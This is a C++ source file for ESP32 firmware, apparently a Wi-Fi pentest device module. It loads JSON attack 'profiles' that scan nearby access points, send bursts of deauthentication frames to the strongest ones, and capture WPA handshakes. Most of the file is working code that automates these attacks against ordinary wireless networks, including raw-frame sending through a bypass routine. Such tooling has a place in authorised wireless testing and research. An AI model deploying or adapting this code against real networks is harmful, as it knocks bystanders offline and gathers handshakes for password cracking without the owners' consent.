#include "bbh_profiles.h"

#include <ArduinoJson.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <algorithm>

#include "core/sd_functions.h"
#include "globals.h"
#include "modules/bbh/bbh_journal.h"
#include "modules/bbh/bbh_wids.h"
#include "modules/wifi/wifi_atks.h"

// Owned by wifi_atks.cpp (not header-declared); attacks need raw-TX wifi mode.
extern bool wifi_atk_setWifi();
extern bool wifi_atk_unsetWifi();

static std::vector<Profile> g_profiles;
static std::vector<ProfileTarget> g_targets; // current profile scan targets, RSSI desc

static bool parseBssid(const String &mac, uint8_t out[6]) {
    return sscanf(mac.c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
                  &out[0], &out[1], &out[2], &out[3], &out[4], &out[5]) == 6;
}

/************************
**  Step: scan (feeds WIDS + builds the target list)
 ************************/
static bool stepScan(ProfileStep &s, String &err) {
    (void)s; (void)err;
    const int n = WiFi.scanNetworks(false, false);
    g_targets.clear();
    for (int i = 0; i < n; i++) {
        const String ssid = WiFi.SSID(i);
        const String bssid = WiFi.BSSIDstr(i);
        const uint8_t ch = (uint8_t)WiFi.channel(i);
        const int rssi = WiFi.RSSI(i);
        bbhWids::ingestAp(bssid, ssid, ch, rssi);
        g_targets.push_back({ssid, bssid, ch, rssi});
    }
    WiFi.scanDelete();
    std::sort(g_targets.begin(), g_targets.end(),
              [](const ProfileTarget &a, const ProfileTarget &b) { return a.rssi > b.rssi; });
    Serial.printf("[PROFILE] scan: %d APs ingested\n", n);
    return n > 0;
}

/************************
**  Step: deauth_burst (N targets x M frames, ESC cancels)
 ************************/
static bool stepDeauthBurst(ProfileStep &s, String &err) {
    if (g_targets.empty()) { err = "no targets (scan step first?)"; return false; }
    if (!wifi_atk_setWifi()) { err = "wifi_atk_setWifi failed"; return false; }
    const int limit = s.top > 0 ? s.top : (int)g_targets.size();
    int targets = 0;
    for (size_t ti = 0; ti < g_targets.size() && (int)ti < limit; ti++) {
        const ProfileTarget &t = g_targets[ti];
        uint8_t bssid[6];
        if (!parseBssid(t.bssid, bssid)) continue;
        wifi_ap_record_t rec;
        memset(&rec, 0, sizeof(rec));
        memcpy(rec.bssid, bssid, 6);
        rec.primary = t.channel;
        if (t.ssid.length()) strncpy((char *)rec.ssid, t.ssid.c_str(), sizeof(rec.ssid) - 1);
        memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
        wsl_bypasser_send_raw_frame(&rec, t.channel, bssid);
        const int frames = s.frames > 0 ? s.frames : 100;
        for (int f = 0; f < frames; f++) {
            send_raw_frame(deauth_frame, sizeof(deauth_frame_default));
            if (check(EscPress)) break;
        }
        targets++;
        Serial.printf("[PROFILE] deauth_burst: %s (ch%d, %d frames)\n",
                      t.bssid.c_str(), t.channel, frames);
    }
    wifi_atk_unsetWifi();
    return targets > 0;
}

/************************
**  Step: capture (blocking per target; ESC cancels)
 ************************/
static bool stepCapture(ProfileStep &s, String &err) {
    if (g_targets.empty()) { err = "no targets (scan step first?)"; return false; }
    const int limit = s.top > 0 ? s.top : 1;
    int done = 0;
    for (size_t ti = 0; ti < g_targets.size() && (int)ti < limit; ti++) {
        const ProfileTarget &t = g_targets[ti];
        Serial.printf("[PROFILE] capture: %s (%s ch%d)\n",
                      t.ssid.c_str(), t.bssid.c_str(), t.channel);
        capture_handshake(t.ssid, t.bssid, t.channel);
        done++;
        if (check(EscPress)) break;
    }
    return done > 0;
}

static bool stepDelay(ProfileStep &s, String &err) {
    (void)err;
    vTaskDelay(pdMS_TO_TICKS(s.durationMs ? s.durationMs : 1000));
    return true;
}

static bool stepReport(ProfileStep &s, String &err) {
    (void)s; (void)err;
    Serial.println("[PROFILE] report: deferred (F8 engagement journal)");
    return true;
}

/************************
**  Profile loading (/profiles/*.json)
 ************************/
bool bbhProfiles::loadFromDir(const String &dir) {
    g_targets.clear();
    std::vector<Profile> loaded;
    FS *fs = nullptr;
    if (!getFsStorage(fs)) return false;
    File d = fs->open(dir);
    if (!d || !d.isDirectory()) return false;
    bool isDir = false;
    d.rewindDirectory();
    String name = d.getNextFileName(&isDir);
    while (name.length() > 0 && loaded.size() < 16) {
        if (!isDir) {
            String lower = name;
            lower.toLowerCase();
            if (lower.endsWith(".json")) {
                File f = fs->open(dir + "/" + name);
                if (f) {
                    JsonDocument doc;
                    const DeserializationError e = deserializeJson(doc, f);
                    f.close();
                    if (e) {
                        Serial.printf("[PROFILE] parse %s: %s\n", name.c_str(), e.c_str());
                    } else {
                        Profile p;
                        p.name = doc["name"].as<String>();
                        if (!p.name.length()) p.name = name.substring(0, name.length() - 5);
                        p.description = doc["description"].as<String>();
                        p.path = dir + "/" + name;
                        const JsonArray steps = doc["steps"].as<JsonArray>();
                        for (JsonObject st : steps) {
                            ProfileStep s;
                            s.doWhat = st["do"].as<String>();
                            s.top = st["top"] | 3;
                            s.frames = st["frames"] | 100;
                            s.durationMs = st["duration_ms"] | 0u;
                            if (s.doWhat.length()) p.steps.push_back(s);
                        }
                        if (p.name.length() && !p.steps.empty()) loaded.push_back(p);
                        else Serial.printf("[PROFILE] skip %s (no name/steps)\n", name.c_str());
                    }
                }
            }
        }
        name = d.getNextFileName(&isDir);
    }
    d.close();
    g_profiles = loaded;
    return !g_profiles.empty();
}

/************************
**  Lookup / run / list
 ************************/
Profile *bbhProfiles::find(const String &nameOrPath) {
    for (auto &p : g_profiles) {
        if (p.name.equalsIgnoreCase(nameOrPath)) return &p;
        if (p.path.equalsIgnoreCase(nameOrPath)) return &p;
    }
    return nullptr;
}

bool bbhProfiles::run(const String &nameOrPath) {
    Profile *p = find(nameOrPath);
    if (!p) {
        Serial.printf("[PROFILE] not found: %s\n", nameOrPath.c_str());
        return false;
    }
    g_targets.clear();
    Serial.printf("PROFILE start %s\n", p->name.c_str());
    bbhJournal::log("profile.start", p->name);
    const size_t n = p->steps.size();
    bool allOk = true;
    for (size_t i = 0; i < n; i++) {
        ProfileStep &s = p->steps[i];
        Serial.printf("PROFILE step=%u/%u do=%s state=running\n",
                      (unsigned)(i + 1), (unsigned)n, s.doWhat.c_str());
        String err;
        bool ok = false;
        if (s.doWhat == "scan") ok = stepScan(s, err);
        else if (s.doWhat == "deauth_burst" || s.doWhat == "deauth") ok = stepDeauthBurst(s, err);
        else if (s.doWhat == "capture") ok = stepCapture(s, err);
        else if (s.doWhat == "delay") ok = stepDelay(s, err);
        else if (s.doWhat == "report") ok = stepReport(s, err);
        else err = "unknown step: " + s.doWhat;
        if (!ok) {
            allOk = false;
            if (err.length()) Serial.printf("[PROFILE] step failed: %s\n", err.c_str());
        }
        Serial.printf("PROFILE step=%u/%u do=%s state=%s\n",
                      (unsigned)(i + 1), (unsigned)n, s.doWhat.c_str(), ok ? "done" : "failed");
    }
    Serial.printf("PROFILE end %s %s\n", p->name.c_str(), allOk ? "done" : "failed");
    bbhJournal::log("profile.end", p->name + " " + String(allOk ? "done" : "failed"));
    return allOk;
}

void bbhProfiles::listToSerial() {
    Serial.printf("PROFILE list (%u)\n", (unsigned)g_profiles.size());
    for (const auto &p : g_profiles) {
        Serial.printf("PROFILE item %s | %u steps | %s | %s\n",
                      p.name.c_str(), (unsigned)p.steps.size(),
                      p.description.c_str(), p.path.c_str());
    }
}

const std::vector<Profile> &bbhProfiles::profiles() { return g_profiles; }
